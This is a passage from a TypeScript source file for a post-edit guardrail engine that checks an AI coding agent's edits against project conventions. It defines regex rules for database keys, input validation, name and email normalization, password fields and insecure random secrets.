/**
 * enigma guardrails: a self-contained, dependency-free convention-enforcement engine.
 *
 * Skills persuade the model but load only when it decides to (progressive disclosure),
 * so a convention that lives only in a skill is often skipped. This engine enforces
 * project conventions OUTSIDE the model, as a post-edit gate: after the agent writes a
 * file, the matching rules run and any violation is fed back so the model self-corrects
 * in the same turn - zero model tokens until a violation, and a tiny message when there
 * is one. Rules are DATA: a rule is one entry (a built-in below or a user entry in
 * ~/.enigma-guardrails.json), never new code.
 *
 * Like guard.ts, this file is BOTH (a) bundled into the CLI - cli.ts imports
 * runGuardrailsHook for the hidden `__guardrails-hook` command each agent's post-edit
 * hook invokes - and (b) the built dist/guardrails.js copied into a repo's .githooks/ as
 * a commit/CI backstop. So it stays self-contained (only Node builtins, plus builtins-only
 * leaf modules tsup inlines, such as private-terms.ts) and its standalone footer fires only
 * when this file is the program entry.
 *
 * Severity model (consistent across the agent hook and the commit backstop):
 *   - block: enforced. Agent hook exits 2 (stderr fed back to the model); commit fails.
 *   - warn:  advisory. Agent hook exits 0 (printed, non-blocking); commit prints, passes.
 *
 * Stage model (GuardrailRule.stage):
 *   - edit (default): the post-edit hook and the commit backstop, which see a WHOLE file.
 *   - diff: only the turn-end sweep in verify.ts, over the lines the change ADDED - which is
 *     what makes a rule affordable when the defect is common in code that already exists.
 *
 * Every finding the model is actually confronted with is appended to the compliance ledger
 * (recordFindings, reported by `enigma guardrails stats`), so a convention the agent keeps
 * skipping is a number rather than a memory. The turn-end output-style gate writes to that same
 * file under the `reply` stage (see LedgerStage); the convention readers exclude those rows.
 */

import { homedir } from "node:os";
import { fileURLToPath } from "node:url";
import { execFileSync } from "node:child_process";
import { basename, dirname, join, resolve, sep } from "node:path";
import { privateMatcherFor, privateValueLines, repoRootOf } from "./private-values";
import { privateTermLines, privateTermMatcher, readPrivateTerms, redactPrivateTerms } from "./private-terms";
import { appendFileSync, mkdirSync, readFileSync, readdirSync, writeFileSync, statSync, existsSync } from "node:fs";

export type Severity = "block" | "warn";

/** When a rule runs: on the edited file, or over the lines a change added (see GuardrailRule.stage). */
export type Stage = "edit" | "diff";

/**
 * What a ledger row is ABOUT, which is a superset of the stages a guardrail rule runs at.
 *
 * `reply` is the turn-end output-style gate (verify.ts): a finding about the agent's prose, not
 * about a convention in the code it produced. It shares this file so there is one place to look
 * for "what does the agent keep getting wrong", and it is marked so the convention readers can
 * leave it out - counting reply padding as a guardrail violation would misreport both numbers.
 */
export type LedgerStage = Stage | "reply";

/** A line whose trimmed start is a comment - the pattern scan skips these to avoid false positives. */
const COMMENT_LINE = /^\s*(\/\/|#|\*|--|<!--|\{?\/\*)/;

/**
 * fe-skeleton-loading's guard and its mitigation set, declared here because a SECOND consumer reads
 * them: viewBlankedWhileLoading skips any line this pair would already report, so one blanked view
 * never arrives as two BLOCK findings with two different messages for one fix.
 */
const SKELETON_GUARD_SRC = "\\bif\\s*\\(\\s*(isLoading|isPending|isFetching|loading|pending)\\s*\\)\\s*return\\s+(null\\b|<\\s*\\w*(Spinner|Loader|Loading|CircularProgress)\\b)";
const SKELETON_SIGNAL_SRC = "skeleton|animate-pulse|shimmer|Suspense|ContentLoader|content-loader|<\\s*Placeholder";

/**
 * Trees the injection and overlay rules skip: a test or fixture builds the unsafe shape ON PURPOSE
 * (to prove a scanner catches it, or to reach a local test server), and generated or vendored code
 * is not the change's to fix. Both forms of each directory glob, because `**\/dist/**` never matches
 * a repository-root `dist/`.
 */
const INJECTION_EXCLUDES = [
    "*.test.*", "*.spec.*", "*.stories.*", "*.min.js", "test_*.py", "*_test.py", "conftest.py",
    "**/tests/**", "tests/**", "**/test/**", "test/**", "**/__tests__/**", "__tests__/**", "**/fixtures/**", "fixtures/**",
    "**/dist/**", "dist/**", "**/build/**", "build/**", "**/.next/**", ".next/**", "**/generated/**",
    "**/node_modules/**", "node_modules/**", "**/vendor/**", "vendor/**", "**/site-packages/**",
];

/** GitHub Actions workflow definitions, at the repository root or in a nested project. */
const WORKFLOW_FILES = [".github/workflows/*.yml", ".github/workflows/*.yaml", "**/.github/workflows/*.yml", "**/.github/workflows/*.yaml"];

/** Files that render UI markup, and the same plus the stylesheets a visual rule also reads. */
const UI_CODE_FILES = ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.html", "*.htm"];
const UI_STYLE_FILES = [...UI_CODE_FILES, "*.css", "*.scss", "*.sass", "*.less"];

/** The injection excludes plus Storybook, which renders a component in isolation on purpose. */
const TELL_EXCLUDES = [...INJECTION_EXCLUDES, "**/stories/**", "stories/**", "**/.storybook/**", "*.story.*"];

/**
 * Code that runs by hand rather than per request - migrations, seeds, maintenance scripts,
 * benchmarks - plus sample trees, where a whole-row read or a per-row query is not a hot path.
 */
const DB_SCRIPT_EXCLUDES = [
    "**/migrations/**", "migrations/**", "**/migration/**", "migration/**", "**/migrate/**", "*migration*", "*_test.*", "*migrate*", "**/seed/**", "**/seeds/**", "seed.*", "seed-*", "*.seed.*",
    "**/scripts/**", "scripts/**", "**/benchmarks/**", "*benchmark*", "**/examples/**", "examples/**",
];

/** One convention rule. `file` rules regex-scan the edited file; `project` rules run a named check. */
export interface GuardrailRule {
    id: string;
    label: string;
    /** Globs the edited file must match for the rule to apply (guardrails uses globToRegExp). */
    files: string[];
    /** Globs that EXCLUDE a file from the rule even if `files` matches (e.g. test files). */
    excludeFiles?: string[];
    /**
     * Match `files`/`excludeFiles` case-insensitively. Off by default, because a glob naming an
     * exact file (CLAUDE.md) must not also match a different one (claude.md). Rules that key on
     * a WORD inside the name need it: the same screen is `login/page.tsx` in one project and
     * `LoginForm.tsx` in the next, and a case-sensitive glob silently covers only the first.
     */
    ignoreFileCase?: boolean;
    scope: "file" | "project";
    /**
     * WHEN the rule runs. "edit" (the default) is the post-edit hook and the commit backstop,
     * which see a WHOLE file - so a rule there has to be precise enough that a repository's
     * pre-existing code does not fire it, or it blocks every unrelated edit and gets switched off.
     *
     * "diff" runs ONLY in the turn-end sweep, against the lines the current change ADDED. That
     * removes the legacy backlog by construction, which is what makes a rule affordable when the
     * defect is common in existing code but must not be written again: it can only fire on code
     * the agent just produced, and it is reported once per turn rather than per edit.
     */
    stage?: Stage;
    /** file scope: regex source matching a violation on a line. */
    pattern?: string;
    /** file scope: regex flags (default "i"). Never include "g" - the engine tests line by line. */
    flags?: string;
    /**
     * file scope: when set, the rule fires ONLY if this regex does NOT match anywhere in the
     * file - i.e. "pattern present without the mitigation". Models "reads input without a
     * schema": pattern = the risky read, absent = the schema/validation signal.
     */
    absent?: string;
    /** project scope: id of a built-in check in PROJECT_CHECKS. */
    check?: string;
    /** file scope: fires when the file is larger than this many bytes (size has no regex form). */
    maxBytes?: number;
    /**
     * file scope: fires when a single project-internal module contributes more than this many
     * named import bindings to the file. A count has no regex form, and the bindings are summed
     * across every statement importing that module, so splitting one import in two cannot dodge it.
     */
    maxNamedImports?: number;
    /**
     * file scope: id of a coded check in FILE_CHECKS, for a violation with no regex form that
     * still lives inside one file (e.g. a call whose options object is missing a key, which
     * needs paren balancing to read across the lines the call spans). Like PROJECT_CHECKS these
     * are code, not data, so a user cannot add one from JSON - add a function there instead.
     */
    fileCheck?: string;
    /** Feedback shown to the model; should name the owning skill so the fix is traceable. */
    message: string;
    severity: Severity;
    skill?: string;
}

/** A single detected violation. */
export interface Finding {
    ruleId: string;
    severity: Severity;
    file: string;
    line?: number;
    message: string;
    skill?: string;
}

/**
 * Built-in rules. Precision over recall: patterns match ONLY unambiguous violations, so a
 * false positive never trains the model (or a committer) to ignore guardrails. The seed is
 * deliberately tiny; extend it via ~/.enigma-guardrails.json or by adding an entry here.
 */
export const BUILTIN_RULES: GuardrailRule[] = [
    {
        id: "db-uuid-pk",
        label: "UUID primary keys",
        // Basename globs (no slash) match at any depth, including the repo root; the dir
        // globs additionally catch non-standard extensions under those folders.
        files: ["*.prisma", "*.sql", "*.entity.ts", "**/migrations/**", "**/entities/**", "**/models/**"],
        scope: "file",
        // Matches only explicit auto-increment identity signals across engines/ORMs.
        // Deliberately does NOT match a plain `INTEGER PRIMARY KEY` (valid in many cases,
        // and used on purpose by enigma's own recall SQLite store).
        pattern: "\\b(?:BIG|SMALL)?SERIAL\\b|\\bAUTO_INCREMENT\\b|\\bIDENTITY\\s*\\(|\\bGENERATED\\s+(?:ALWAYS|BY\\s+DEFAULT)\\s+AS\\s+IDENTITY\\b|@default\\(autoincrement\\(\\)\\)|@PrimaryGeneratedColumn\\(\\s*(?:\\)|[\"']increment[\"'])",
        flags: "i",
        message: "Use UUID primary keys, never auto-increment / SERIAL / IDENTITY / AUTO_INCREMENT (database-expert). Generate a UUID (prefer UUIDv7 or ULID) at the application layer or via a database uuid default.",
        severity: "block",
        skill: "database-expert",
    },
    {
        id: "db-ts-orm-prisma",
        label: "Prisma as the default ORM (TypeScript)",
        files: ["package.json", "*.sql", "schema.ts", "ormconfig.*", "data-source.ts", "knexfile.*", "drizzle.config.*"],
        scope: "project",
        check: "ts-relational-no-prisma",
        message: "This is a TypeScript project on a relational datastore without Prisma. Prefer Prisma as the default ORM for new TypeScript work (database-expert).",
        severity: "warn",
        skill: "database-expert",
    },
    {
        id: "db-sqlite-app-datastore",
        label: "PostgreSQL as the default relational engine",
        // Basename glob, so it covers schema.prisma at any depth (a `**/*.prisma` glob would
        // miss a root-level one - the documented gotcha).
        files: ["*.prisma"],
        scope: "file",
        // A Prisma DATASOURCE on sqlite: the app's own database, declared by the ORM this policy
        // already defaults to. `provider` also appears in generator blocks, but only a datasource
        // ever names sqlite, so the value alone is the discriminator.
        // WHY THIS SHAPE AND NOT A DEPENDENCY CHECK: a Prisma project declares NO sqlite driver in
        // package.json (Prisma bundles its own), so the package.json signature that would look
        // natural here misses the exact stack an agent scaffolds. Measured over the corpus: 14
        // prisma schemas, every datasource already postgresql, and 0 package.json files declaring
        // a sqlite driver at all - so this rule is a scaffolding guard with no legacy backlog to
        // flag, which is also why it is the only slice of the convention worth gating.
        pattern: "provider\\s*=\\s*[\"']sqlite[\"']",
        absent: "enigma:allow-sqlite",
        message: "SQLite as the application datastore. SQLite is one file with one writer: it is right for a local-first or embedded store (a CLI's own state, a desktop or mobile app, a local cache or index, a test fixture) and wrong for anything deployed, replicated, or written to by a background worker - and moving off it later is a migration with downtime, not a config change. Default to PostgreSQL: real write concurrency, native uuid/jsonb/arrays/enums/timestamptz, partial and GIN indexes, partitioning and read replicas, plus pgvector, pg_trgm and PostGIS instead of a second service. On serverless put a pooler in front (PgBouncer, Prisma Accelerate, the provider's pooled endpoint); the constraint there is connection count, not the engine. If this datastore is deliberately local-first or embedded, mark it with an `enigma:allow-sqlite` note (database-expert).",
        severity: "block",
        skill: "database-expert",
    },
    {
        id: "be-validate-input-ts",
        label: "Validate request input (TypeScript)",
        files: ["*.ts", "*.js", "*.mts", "*.cts"],
        excludeFiles: ["*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**"],
        scope: "file",
        // Fires only on ASSIGNING the request BODY to a variable (where validation belongs) with
        // no schema-validation signal in the file. Deliberately NOT req.query/req.params (single
        // scalars, usually validated inline) and NOT a body passed as a bare arg (e.g. to a logger)
        // - real-world scanning showed those are the false-positive sources. The absent set is BROAD
        // (every common validator) so any validated file is skipped: precision over recall.
        pattern: "=\\s*req\\.body\\b|=\\s*(await\\s+)?request\\.json\\(\\)|=\\s*ctx\\.request\\.body\\b|=\\s*await\\s+c\\.req\\.json\\(",
        absent: "z\\.|\\.parse\\(|\\.safeParse\\(|\\.validate\\(|\\.assert\\(|valibot|\\byup\\b|\\bjoi\\b|\\bJoi\\b|\\bajv\\b|superstruct|typebox|@sinclair|arktype|io-ts|runtypes|@Body\\(|class-validator|express-validator|zodResolver|Type\\.Object|checkSchema|celebrate",
        message: "Reads request input without validating it. Parse every input through a schema (Zod, or valibot/yup/...) - never trust an unvalidated shape. For a tagged/event union, validate the discriminant AND that variant's body (validation-policy, backend-policy).",
        severity: "warn",
        skill: "validation-policy",
    },
    {
        id: "be-validate-input-py",
        label: "Validate request input (Python)",
        files: ["*.py"],
        excludeFiles: ["test_*.py", "*_test.py", "conftest.py", "**/tests/**"],
        scope: "file",
        // Assigns the request body to a variable with no schema-validation signal. request.data is
        // intentionally omitted (raw-bytes reads - webhook HMAC, proxying - are not schema surfaces).
        // The absent set is broad to skip any validated file (Pydantic, marshmallow, Django forms, ...).
        pattern: "=\\s*request\\.get_json\\(|=\\s*(await\\s+)?request\\.json\\b|=\\s*request\\.form\\b|=\\s*request\\.POST\\b",
        absent: "BaseModel|pydantic|marshmallow|serializers|TypeAdapter|field_validator|@validator|model_validate|is_valid\\(|forms\\.|ModelForm|cerberus|voluptuous|jsonschema|@dataclass|\\.load\\(|Schema\\(",
        message: "Reads the raw request body without a schema. Validate with Pydantic (BaseModel / model_validate) - or the stack's validator - and discriminate the payload by its type/event (validation-policy, backend-policy).",
        severity: "warn",
        skill: "validation-policy",
    },
    {
        id: "val-email-normalize",
        label: "Email is normalized before it is validated",
        files: ["*.ts", "*.tsx", "*.js", "*.jsx", "*.mts", "*.cts", "*.mjs", "*.vue", "*.svelte"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "*.d.ts", "*.min.js",
            "**/dist/**", "**/build/**", "**/_build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "_build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // An email schema declared with no normalization anywhere in the file. The three forms
        // cover the ecosystem: `.string()...email(` (zod 3, yup, joi), `z.email(` (zod 4) and
        // `v.email(` (valibot). Measured over ~2500 files of real product repos: 10 files declare
        // an email schema, 7 normalize nothing - all 7 genuine (invitation forms, backend request
        // schemas, an auth route), 0 false positives. `absent` keys on CASE-FOLDING only, not on
        // trimming: an email schema that trims but keeps the case still lets "A@x.com" and
        // "a@x.com" become two accounts, which is the defect. It stays file-scoped (the engine has
        // no line-scoped absent), so a file that lowercases anything at all clears - a deliberate
        // false negative, precision over recall.
        pattern: "\\.string\\(\\)[^\\n]*\\.email\\(|\\bz\\.email\\(|\\bv\\.email\\(",
        absent: "toLowerCase|lowercase\\(|normalizeEmail|enigma:allow-raw-email",
        message: "Email schema with no normalization. An address pasted with a leading space or typed in mixed case must reduce to ONE stored value, or the lookup misses, the uniqueness check passes, and the user ends up with a second account. Normalize inside the schema so no caller can forget it: Zod `z.string().trim().toLowerCase().pipe(z.email())` - the order matters, `z.email().trim()` validates first and rejects a pasted \" a@b.com\" - Yup `.trim().lowercase().email()`, Pydantic a `field_validator(mode=\"before\")`. Use the same schema on the client and the server. If this address must keep its case, mark it with an `enigma:allow-raw-email` note (validation-policy).",
        severity: "block",
        skill: "validation-policy",
    },
    // NOTE: there is deliberately no "URL check that patches the value first" rule, though that
    // exact shape is what makes a link field accept anything: `z.url().safeParse(v.startsWith("http")
    // ? v : "https://" + v)` passes for `asdf`, because `https://asdf` IS a syntactically valid URL.
    // The signature (a scheme interpolated into the string being parsed) does not survive
    // measurement: 7 hits across the corpus and 5 are legitimate canonicalization for DISPLAY or
    // parsing (build a URL to read its hostname), which is the same code shape with none of the
    // defect. Telling them apart needs to know whether the result is a VERDICT or a value, which
    // is not in the line. It stays in validation-policy ("A check that cannot fail is not
    // validation") together with the URL-or-handle canonicalization rule.
    // NOTE: no Go/Rust input-validation rule. Go's manual validation (`if in.X == ""`) is
    // idiomatic and has no detectable signature, and Rust's serde typed deserialization already
    // enforces shape - a rule for either would false-positive. The generic "validate every input"
    // principle for those languages lives in the always-on memory kernel instead.
    {
        id: "fe-marquee-duration",
        label: "Looping row driven by a speed, not a duration",
        files: ["*.ts", "*.tsx", "*.js", "*.jsx", "*.css", "*.scss", "*.astro", "*.vue", "*.svelte"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "*.stories.*", "*.min.js", "*.min.css",
            "**/tests/**", "tests/**", "**/__tests__/**", "__tests__/**",
            "**/dist/**", "dist/**", "**/build/**", "build/**",
            "**/node_modules/**", "node_modules/**", "**/vendor/**", "vendor/**",
        ],
        ignoreFileCase: true,
        scope: "file",
        // Only newly written code: a duration-driven marquee is common in existing
        // pages, and the rule has to name the one being added, not the backlog.
        stage: "diff",
        // A duration named on the same line as the looping row it drives. Requiring
        // both words keeps every unrelated animation-duration out of the match.
        pattern: "(marquee|ticker|logo-?wall|infinite-?scroll)[^\\n]*(animation-duration|animationDuration|--duration)|(animation-duration|animationDuration|--duration)[^\\n]*(marquee|ticker|logo-?wall|infinite-?scroll)",
        absent: "px/s|pixels per second|pixelsPerSecond|\\bspeed\\b|@enigmax/primitives|useMarquee|createMarquee|enigma:allow-marquee-duration",
        message: "Looping row driven by a duration. A lap is as long as its content, so the speed becomes content/duration and the row runs faster every time an item is added - measured at 45, 67 and 87 px/s for one rail at 10, 15 and 20 items. Take a speed in px/s and derive the duration, or use the primitive that already does: `enigma add marquee` (@enigmax/primitives), which also measures the lap from the DOM instead of computing it. Mark the line `enigma:allow-marquee-duration` when the duration is genuinely the contract.",
        severity: "warn",
        skill: "frontend-policy",
    },
    {
        id: "fe-scroll-chaining",
        label: "A scroll region contains its own scroll",
        files: ["*.css", "*.scss", "*.less", "*.tsx", "*.jsx", "*.astro", "*.vue", "*.svelte"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "*.stories.*", "*.min.js", "*.min.css",
            "**/tests/**", "tests/**", "**/__tests__/**", "__tests__/**",
            "**/dist/**", "dist/**", "**/build/**", "build/**",
            "**/node_modules/**", "node_modules/**", "**/vendor/**", "vendor/**",
        ],
        scope: "file",
        stage: "diff",
        // A VERTICAL scroll container, in CSS or in Tailwind. `overflow-x` is left alone: a wide
        // table scrolling sideways chains into nothing anybody notices, and including it doubled
        // the rule's noise for no defect.
        pattern: "overflow(-y)?\\s*:\\s*(auto|scroll)|\\boverflow-y-(auto|scroll)\\b",
        // Any mention anywhere in the file, in either spelling, and the file has clearly thought
        // about it - one declaration usually covers the pane the rule is about.
        absent: "overscroll-behavior|\\boverscroll-(y-)?(contain|none|auto)\\b|enigma:allow-scroll-chaining",
        message: "This file makes something scroll but never mentions overscroll-behavior, so its scroll CHAINS: the wheel reaches the end of this box and keeps going into whatever is behind it. In a two-pane view - a list beside the record, a tree beside the editor, a thread beside the conversation - that is the reading pane dragging the list along with it, which is the single most-missed part of a multi-pane layout because it only shows up once content is long enough to reach an end. Add `overscroll-behavior: contain` (Tailwind `overscroll-contain`) to the scroll container, and check the other two halves while you are there: the shell is the viewport (`height: 100dvh; overflow: hidden`) and each pane carries `min-height: 0`, or the pane grows instead of scrolling and the page scrolls in its place. Deliberate - a page-level scroller, or an effect that must reach the browser - mark it `enigma:allow-scroll-chaining` (frontend-policy).",
        severity: "warn",
        skill: "frontend-policy",
    },
    {
        id: "fe-pointer-capture-drag",
        label: "Drag bound to window, not setPointerCapture",
        files: ["*.ts", "*.tsx", "*.js", "*.jsx", "*.astro", "*.vue", "*.svelte"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "*.stories.*", "*.min.js",
            "**/tests/**", "tests/**", "**/__tests__/**", "__tests__/**",
            "**/dist/**", "dist/**", "**/build/**", "build/**",
            "**/node_modules/**", "node_modules/**", "**/vendor/**", "vendor/**",
        ],
        scope: "file",
        stage: "diff",
        pattern: "\\.setPointerCapture\\s*\\(",
        absent: "enigma:allow-pointer-capture",
        message: "setPointerCapture retargets the compatibility mouse events too, so a plain click on a descendant arrives on the capturing element and the descendant's link never opens - a row of nine logo links quietly stops being nine links and nothing in the source looks wrong. Bind pointermove/pointerup/pointercancel to `window` instead, which is all the capture was for: a mousedown already captures the mouse at the OS level, so a release outside the window still arrives. Fine when the element has no interactive descendants (a slider thumb, a resize handle) - mark it `enigma:allow-pointer-capture` there (frontend-policy).",
        severity: "warn",
        skill: "frontend-policy",
    },
    {
        id: "fe-password-input",
        label: "Reusable password input (show/hide)",
        files: ["*.tsx", "*.jsx"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "*.stories.*", "*.min.js",
            "**/tests/**", "tests/**", "**/__tests__/**", "__tests__/**", "**/stories/**", "stories/**",
            "**/dist/**", "dist/**", "**/build/**", "build/**", "**/_build/**", "_build/**",
            "**/node_modules/**", "node_modules/**", "**/vendor/**", "vendor/**",
        ],
        scope: "file",
        // A raw lowercase <input type="password"> (not a component) with no show/hide toggle in the
        // file. flags:"" = case-sensitive so a capitalized <Input> component is NOT matched; a
        // literal type="password" only, so a dynamic type={visible?...} toggle is not matched either.
        pattern: "^(?!.*enigma:).*<input\\b[^>]*type=[\"']password[\"']",
        flags: "",
        absent: "showPassword|setShowPassword|togglePassword|revealPassword|passwordVisible|isPasswordVisible|showPw|hidePassword|enigma:allow-raw-password-input",
        message: "Raw <input type=\"password\">: use the shared reusable Input component (which renders a show/hide toggle for passwords) instead of a bare input, or add the toggle (frontend-policy). Mark the line `enigma:` or add `enigma:allow-raw-password-input` to the file where the field is deliberately bare.",
        // BLOCK for the same reason as fe-ellipsis-without-overflow, and it is the same class of
        // routing failure: a warn is never fed back by the hook and never denies the stop at turn
        // end, while "one Input that renders a show/hide toggle for a password" is an always-on
        // kernel convention the model is expected to apply, not advice it may weigh. It is the
        // reverse of the two rules that stay warn - the criterion is the backlog, and this rule
        // has none: measured over 39316 files of the whole local
        // corpus, 75 candidate lines and 0 findings - every real password field already carries a
        // toggle, so it fires on a bare one an agent writes and on nothing else.
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-name-input-capitalize",
        label: "A person-name field capitalizes its words",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.html", "*.htm"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/stories/**", "*.stories.*", "*.min.js",
            "**/dist/**", "**/build/**", "**/_build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "_build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // A field that holds a PERSON's name, with no autocapitalize anywhere in the file. On a
        // phone the keyboard defaults to sentence capitalization, so the user types "juan perez"
        // and that is what gets stored; `autocapitalize="words"` is the one attribute that fixes
        // it, and it is inert on a desktop keyboard.
        // PRECISION comes from the token set, measured over ~2500 files of real product repos.
        // Only names that can ONLY be a person's are matched: the HTML autofill tokens (which the
        // spec defines as the person's name) and first/last/surname/apellido field names. `name`,
        // `nombre` and `fullname` are deliberately EXCLUDED - every one of their hits in the
        // corpus was an entity name (a project, a team, a token, a webhook), which must not be
        // title-cased. With that set: 8 findings, all genuine person-name inputs, 0 false
        // positives; the one file that already sets autocapitalize is correctly cleared.
        pattern: "autocomplete=\\{?[\"'](?:name|given-name|family-name|additional-name|honorific-prefix)[\"']|(?:\\bname|\\bid|\\bfor|formControlName)=\\{?[\"'](?:first[-_]?name|last[-_]?name|given[-_]?name|family[-_]?name|surname|apellidos?)[\"']",
        absent: "autocapitalize|enigma:allow-no-capitalize",
        message: "Person-name field with no capitalization rule. Phone keyboards capitalize SENTENCES, so a name typed on mobile is stored as \"juan perez\": add `autocapitalize=\"words\"` (plus `spellcheck=\"false\"` and `autocorrect=\"off\"`, and the matching `autocomplete` token). The attribute only covers typing, so normalize the value too - trim, collapse inner spaces, and uppercase the first letter of every word - on blur and again on the server, uppercasing ONLY that letter so `McDonald`, `O'Brien` and `van der Berg` survive. Best placed once in the shared Input/TextField component, selected by a prop. For a field that must keep what was typed, add an `enigma:allow-no-capitalize` note (frontend-policy, validation-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-name-value-normalize",
        label: "A person-name value is normalized, not just autocapitalized",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.html", "*.htm"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/stories/**", "*.stories.*", "*.min.js",
            "**/dist/**", "**/build/**", "**/_build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "_build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // The twin of fe-name-input-capitalize, and the half that actually reaches the stored
        // value: `autocapitalize` is a KEYBOARD hint. A phone honours it, a physical keyboard
        // ignores it entirely, so "juan perez" typed on a laptop is stored exactly like that and
        // the field looks broken to the user who typed it. The attribute alone clears the other
        // rule, which is how a form ends up with the attribute and no normalization at all.
        // Same person-name token set (see there for why `name`/`fullname` are excluded).
        pattern: "autocomplete=\\{?[\"'](?:name|given-name|family-name|additional-name|honorific-prefix)[\"']|(?:\\bname|\\bid|\\bfor|formControlName)=\\{?[\"'](?:first[-_]?name|last[-_]?name|given[-_]?name|family[-_]?name|surname|apellidos?)[\"']",
        absent: "capitalizeWords|capitalizeName|capitalizeEach|toTitleCase|titleCase|startCase|properCase|normalizeName|normalizePerson|capitalize\\(|charAt\\(0\\)\\.toUpperCase|enigma:allow-no-capitalize",
        message: "Person-name field with no value normalization. `autocapitalize=\"words\"` only shapes the phone keyboard - a physical keyboard ignores it, so \"juan perez\" is stored verbatim. Normalize the VALUE with the shared normalizer (validation-policy): trim, collapse inner spaces, and uppercase the first letter of every word, ONLY that letter, so `McDonald`, `O'Brien` and `van der Berg` survive. Run it on blur (never on every keystroke - it moves the caret and breaks IME composition) and again on the server, which is the copy that decides what is stored. Put it in the shared Input/TextField so the next form gets it by construction. For a field that must keep exactly what was typed, add an `enigma:allow-no-capitalize` note (validation-policy, frontend-policy).",
        severity: "block",
        skill: "validation-policy",
    },
    {
        id: "fe-new-password-affordance-on-signin",
        label: "The strength meter belongs on a new password, not on sign-in",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.html", "*.htm"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        fileCheck: "fe-new-password-affordance-on-signin",
        message: "A new-password affordance on a sign-in form. The five-bar strength meter, the generator and the breach check exist for a form that CREATES a password - registration, a reset, a change-password screen - and each is wrong here in its own way: the meter scores a password the visitor already has and cannot change from this screen, so it is noise at best and an accusation at worst; the generator offers to replace the one they are trying to type; and the breach check sends a hash of a real credential on every sign-in attempt. What DOES belong on sign-in is the same format VALIDATION the creation form applied - minimum length, the character rules, the normalizer - because a password that cannot satisfy the rules it was created under cannot be the right one, so the client refuses to send it and the server never sees the attempt. Keep the validation and the reveal toggle; drop the meter, the generator and the breach check. The file says which side it is on through `autocomplete=\"current-password\"`; a change-password screen carries a `new-password` field too and is not flagged. Mark the line with an `enigma:` note if this one really is a creation form (frontend-policy, security-policy, validation-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-password-reveal-hand-rolled",
        label: "Password reveal toggled by hand",
        files: ["*.ts", "*.tsx", "*.js", "*.jsx", "*.astro", "*.vue", "*.svelte"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "*.stories.*", "*.min.js",
            "**/tests/**", "tests/**", "**/__tests__/**", "__tests__/**",
            "**/dist/**", "dist/**", "**/build/**", "build/**",
            "**/node_modules/**", "node_modules/**", "**/vendor/**", "vendor/**",
        ],
        scope: "file",
        stage: "diff",
        // The ternary that switches a field's type, in either order. Precise enough that
        // it does not fire on anything else that mentions both words.
        pattern: "[\"']password[\"']\\s*:\\s*[\"']text[\"']|[\"']text[\"']\\s*:\\s*[\"']password[\"']",
        absent: "@enigmax/primitives|useInput|createInput|<Input|enigma:allow-password-toggle",
        message: "A password reveal written by hand. Three things go wrong here and each has been measured: a `<button>` with no `type=\"button\"` defaults to submit, so looking at your password posts the half-filled form; pressing the button pulls focus out of the field unless `mousedown` is prevented; and assigning `input.type` inside a click handler resets the caret to 0 in Chromium ONE MACROTASK later, so a restore that runs inline silently loses. `enigma add input` (@enigmax/primitives) is that behaviour with a test for each, and brings the generator, the strength meter and the breach check as props you can leave off. Mark the line `enigma:allow-password-toggle` to keep your own.",
        severity: "warn",
        skill: "frontend-policy",
    },
    {
        id: "sec-generated-secret-math-random",
        label: "A secret generated from Math.random",
        files: ["*.ts", "*.tsx", "*.js", "*.jsx", "*.mjs", "*.cjs", "*.astro", "*.vue", "*.svelte"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "*.stories.*", "*.min.js",
            "**/tests/**", "tests/**", "**/__tests__/**", "__tests__/**",
            "**/dist/**", "dist/**", "**/build/**", "build/**",
            "**/node_modules/**", "node_modules/**", "**/vendor/**", "vendor/**",
        ],
        scope: "file",
        // Both orders on one line: the word that says what is being made, and the call
        // that makes it predictable.
        pattern: "(?:password|passphrase|secret|token|otp|api[_-]?key|recovery[_-]?code|session[_-]?id)[^\\n]{0,80}Math\\.random|Math\\.random[^\\n]{0,80}(?:password|passphrase|secret|token|otp|api[_-]?key|recovery[_-]?code|session[_-]?id)",
        absent: "getRandomValues|randomBytes|randomUUID|enigma:allow-insecure-random",
        message: "A secret built from Math.random. It is a fast PRNG, not a CSPRNG: its state is recoverable from a handful of outputs, so anyone who sees one generated value can predict the next. Use `crypto.getRandomValues` in a browser or `crypto.randomBytes` in Node, and draw each index by REJECTION rather than `% alphabet.length`, which is biased because 2^32 is not a multiple of most alphabet sizes. `enigma add input` (@enigmax/primitives) exports `generatePassword` doing both, and throwing rather than falling back when no CSPRNG is available - a generator that quietly produces predictable secrets is worse than one that refuses, because nothing downstream can tell the difference. Mark the line `enigma:allow-insecure-random` where the value is genuinely not a secret.",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "fe-clipboard-fallback-unchecked",
        label: "Copy fallback whose result is thrown away",
        files: ["*.ts", "*.tsx", "*.js", "*.jsx", "*.mjs", "*.astro", "*.vue", "*.svelte"],
        excludeFiles: [
